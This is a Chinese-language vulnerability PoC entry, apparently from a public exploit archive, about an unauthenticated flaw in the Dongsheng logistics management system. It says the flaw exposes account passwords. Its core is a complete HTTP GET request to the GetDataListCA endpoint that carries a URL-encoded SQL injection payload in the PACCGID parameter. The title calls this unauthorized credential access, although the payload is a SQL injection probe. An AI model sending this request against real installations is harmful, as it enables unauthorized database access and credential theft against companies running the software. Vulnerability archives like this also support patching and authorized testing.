---
title: 东胜物流信息管理系统 GetDataList 未授权获取账号密码
cve: ''
severity: 高危
type: 认证绕过/未认证
vendor: 东胜
product: 东胜物流管理软件
published: '2024-06-06'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7237.html
biupoc_url: https://poc.biu.life/ti/9ks6xAPAf-vU1m10D9W7RrunPq7mVE36K-2mSF9mKA8w2mrjDfFbfZhayt7d4qSpdojzYoIEo81QO2oa0B8jkY1F3MSi-gzPy_WQxzqNuN9R4v_wgsUFM9j1tmj-MBSUzQ
references:
- https://www.ddpoc.com/DVB-2024-7237.html
---

# 东胜物流信息管理系统 GetDataList 未授权获取账号密码

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9ks6xAPAf-vU1m10D9W7RrunPq7mVE36K-2mSF9mKA8w2mrjDfFbfZhayt7d4qSpdojzYoIEo81QO2oa0B8jkY1F3MSi-gzPy_WQxzqNuN9R4v_wgsUFM9j1tmj-MBSUzQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：认证绕过/未认证
- **影响产品**：东胜物流管理软件
- **收录日期**：2024-06-06
- **PoC 状态**：Public

## 描述

东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。东胜物流信息管理系统存在未授权漏洞，攻击者可以通过该接口获取账号密码。

## PoC

```http
GET /MvcShipping/MsCwGenlegAccitems/GetDataListCA?PACCGID=1%27%29+AND+6782+IN+%28SELECT+%28CHAR%28113%29%2BCHAR%28113%29%2BCHAR%28120%29%2BCHAR%28118%29%2BCHAR%28113%29%2B%28SELECT+%28CASE+WHEN+%286782%3D6782%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%29+END%29%29%2BCHAR%28113%29%2BCHAR%2898%29%2BCHAR%28106%29%2BCHAR%28106%29%2BCHAR%28113%29%29%29--+OevW HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0
```

独立文件：[`pocs/2024/2024_东胜物流信息管理系统-getdatalist-未授权获取账号密码.http`](../../pocs/2024/2024_东胜物流信息管理系统-getdatalist-未授权获取账号密码.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7237.html
